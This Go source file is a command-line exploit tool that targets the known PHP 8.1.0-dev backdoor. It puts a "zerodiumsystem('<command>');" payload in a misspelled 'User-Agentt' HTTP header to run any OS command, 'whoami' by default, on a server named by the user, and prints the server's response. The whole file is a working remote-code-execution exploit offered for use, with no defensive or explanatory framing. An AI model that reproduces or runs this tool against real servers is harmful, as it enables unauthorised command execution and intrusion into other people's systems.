package main

import (
	"bufio"
	"context"
	"flag"
	"fmt"
	"io"
	"log"
	"net/http"
	"os"
	"os/signal"
	"strings"
	"syscall"
	"time"
)

func handleTermination(cancel context.CancelFunc) {
	fmt.Printf("Terminating application...\n")
	log.Printf("Terminating application\n")
	cancel()
	os.Exit(0)
}

// Thanks to https://www.digitalocean.com/community/tutorials/how-to-make-http-requests-in-go
// https://dev.to/jones_charles_ad50858dbc0/mastering-http-clients-in-go-your-guide-to-the-nethttp-package-2d8b
func main() {
	gracefulShutdown := make(chan os.Signal, 1)
	signal.Notify(gracefulShutdown, syscall.SIGINT, syscall.SIGTERM)
	ctx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
	defer cancel()

	var targetURL string
	var cmd string

	flag.StringVar(&targetURL, "u", "", "target URL like 'http://69.69.69.69:9000'")
	flag.StringVar(&cmd, "c", "whoami", "Enter a OS command here like 'whoami'")
	flag.Parse()

	if targetURL == "" {
		log.Fatal("You must provide -u <url>")
	}

	if len(os.Args) != 5 {
		fmt.Printf("Number of flags(2) and args(2) provide does not equal 4: %v", os.Args)
		os.Exit(1)
	}

	payloadBuilder := strings.Builder{}
	payloadBuilder.WriteString("zerodiumsystem('" + cmd + "');")

	requestURL := fmt.Sprintf("%s", targetURL)
	req, err := http.NewRequestWithContext(ctx, "GET", requestURL, nil)
	if err != nil {
		fmt.Printf("Request creation failed: %v", err)
		os.Exit(1)
	}
	req.Header.Set("User-Agent", "Mozilla/5.0 (X11; Linux x86_64; rv:78.0) Gecko/20100101 Firefox/78.0")
	req.Header.Set("User-Agentt", payloadBuilder.String())

	res, err := http.DefaultClient.Do(req)
	if err != nil {
		fmt.Printf("client: error making http request: %s\n", err)
		os.Exit(1)
	}

	fmt.Printf("client: got response!\n")
	fmt.Printf("client: status code: %d\n", res.StatusCode)

	defer res.Body.Close()
	scanner := bufio.NewScanner(res.Body)
	for i := 0; scanner.Scan() && i < 5; i++ {
		fmt.Println(scanner.Text())
	}

	if err := scanner.Err(); err != nil {
		panic(err)
	}

	bodyBytes, err := io.ReadAll(res.Body)
	if err != nil {
		fmt.Printf("client: could not read response body: %s\n", err)
		os.Exit(1)
	}
	fmt.Printf("Response Body:\n%s\n", string(bodyBytes))

	<-gracefulShutdown
	_, cancel = context.WithTimeout(context.Background(), 3*time.Second)
	defer handleTermination(cancel)
}
